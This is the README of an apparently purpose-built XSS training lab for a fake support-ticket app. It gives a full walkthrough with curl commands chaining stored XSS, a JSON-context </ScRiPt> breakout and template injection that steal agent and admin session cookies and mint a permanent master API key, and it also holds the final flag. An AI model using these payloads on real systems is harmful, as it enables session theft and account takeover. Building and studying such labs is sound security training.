# SupportDeskPro — Boss App

**Category:** 03-xss
**Stack:** Node.js / Express / jsdom
**Port:** 11000

---

## Scenario

SupportDeskPro is a customer support ticketing system with three
privilege tiers: **Customer** (you) → **Support Agent** (reviews the
new ticket queue) → **Admin** (reviews escalations, can issue
permanent API keys). Nobody looks at tickets with a browser in this
lab — "review" means a headless bot with a real session cookie visits
the relevant page, exactly like the jsdom "admin bot" used throughout
this category's standalone labs. That's what makes every stage here
genuinely curl-automatable.

Your objective isn't just "pop an alert." It's full, persistent
privilege escalation: customer → agent → admin → a permanent master
API key, three different XSS techniques chained together, each stage
gated behind the cookie the previous stage stole.

## Quick Start

```bash
chmod +x run.sh
./run.sh   # port 11000
```

Visit: `http://localhost:11000`

Point Burp Suite at your browser before you start.

---

## Attack Chain

### Stage 1 — Stored XSS (denylist gap) → steal the AGENT session

`POST /tickets` runs subject/description through a denylist that
strips `<script`, `onerror`, and `onclick` — but forgets `onload` and
`ontoggle`. `<svg onload=...>` fires with zero interaction.

```bash
curl -s -X POST http://localhost:11000/tickets \
  --data-urlencode "subject=Login broken" \
  --data-urlencode "description=<svg onload=\"fetch('/exfil?role=agent&stolen='+document.cookie)\">"
```

Trigger the agent to review the queue (this is the "bot visit" — the
stored payload fires when it loads `/tickets` carrying a real
`agent_session` cookie):

```bash
curl -s -X POST http://localhost:11000/agent/review-queue
```

Check progress and pull the stolen cookie out of your collector:

```bash
curl -s http://localhost:11000/api/chain-status
```

`stage1_stolen_value` will look like `agent_session=agent-xxxxxxxx` —
the part after `=` is your agent session value.

### Stage 2 — JSON-context injection (case-sensitive filter gap) → steal the ADMIN session

*Requires the Stage 1 agent cookie — `/agent/escalate` is gated.*

`POST /agent/escalate` stores a `note` after stripping the exact-case
literal `</script>` — but HTML tag matching is case-insensitive, so a
mixed-case `</ScRiPt>` ends the real `<script>` block early regardless
of where it sits, even inside a JSON string. Everything after that
point is parsed as fresh HTML.

**Quoting note:** the note gets embedded via `JSON.stringify()`, which
escapes literal `"` characters (but not `'` or `` ` ``) — so the
payload below deliberately uses a single-quoted HTML attribute and a
backtick template literal for the JS string, with **no double quotes
anywhere**.

```bash
curl -s -X POST http://localhost:11000/agent/escalate \
  -H "Cookie: agent_session=<your stage-1 agent value>" \
  --data-urlencode "ticketId=<id from stage 1>" \
  --data-urlencode "note=</ScRiPt><svg onload='fetch(\`/exfil?role=admin&stolen=\`+document.cookie)'>"
```

Trigger the admin to review escalations (same agent cookie — this
endpoint is agent-gated too):

```bash
curl -s -X POST http://localhost:11000/admin/review-escalations \
  -H "Cookie: agent_session=<your stage-1 agent value>"
```

`stage2_stolen_value` in `/api/chain-status` will now show
`admin_session=admin-xxxxxxxx`.

### Stage 3 — Client-side template injection ("this" leak) → permanent master key

*Requires the Stage 2 admin cookie — `/admin/template-preview` is
gated.*

`POST /admin/template-preview` runs the submitted template through a
flattening filter (strips quotes/backticks/whitespace/`+` before
checking) and rejects anything spelling "constructor" — closing the
`[]['con'+'structor']` concatenation trick. It doesn't matter: a
function created by `new Function()` runs in non-strict mode, and an
ordinary function call's `this` defaults to the real global object —
no property-chain needed to reach it at all. `{{this.fetch(...)}}`
works directly.

```bash
curl -s -X POST http://localhost:11000/admin/template-preview \
  -H "Cookie: admin_session=<your stage-2 admin value>" \
  --data-urlencode 'template={{this.fetch(`/admin/api/issue-master-key?session=${document.cookie}`).then(r=>r.text()).then(t=>this.fetch(`/exfil?role=master&stolen=${t}`))}}'
```

Trigger the admin to preview it (same admin cookie):

```bash
curl -s -X POST http://localhost:11000/admin/review-template-preview \
  -H "Cookie: admin_session=<your stage-2 admin value>"
```

**FINAL FLAG:** `SDP{stored_xss_json_context_csti_full_privilege_chain}`

---

## Progress Check

```bash
curl -s http://localhost:11000/api/chain-status
```

Returns per-stage completion flags, the raw cookie/key value your
payload exfiltrated at each stage (so you don't need server console
access to keep going), a hint for the next stage, and the final flag
once Stage 3 completes.

---

## Chain Summary

```
[Stage 1]  Stored XSS, onload/ontoggle denylist gap → agent session stolen
    ↓
[Stage 2]  JSON-context injection, case-sensitive </script> filter gap
           (gated behind the agent cookie) → admin session stolen
    ↓
[Stage 3]  Client-side template injection, bare `this` leak
           (gated behind the admin cookie) → permanent master API key
    ↓
[Owned]    Master key is independent of any session — it doesn't expire
           or get invalidated when the original XSS is ever patched.
```

Each stage is a technique from this category's standalone labs
(Lab 2's stored-XSS pattern plus Lab 4/5's denylist-gap lesson, Lab 6's
JSON-context case bypass, Lab 7's CSTI `this` discovery) — chained into
the kind of real, escalating compromise a single stored XSS finding
can actually lead to when an app trusts cookies for privilege instead
of re-validating server-side.
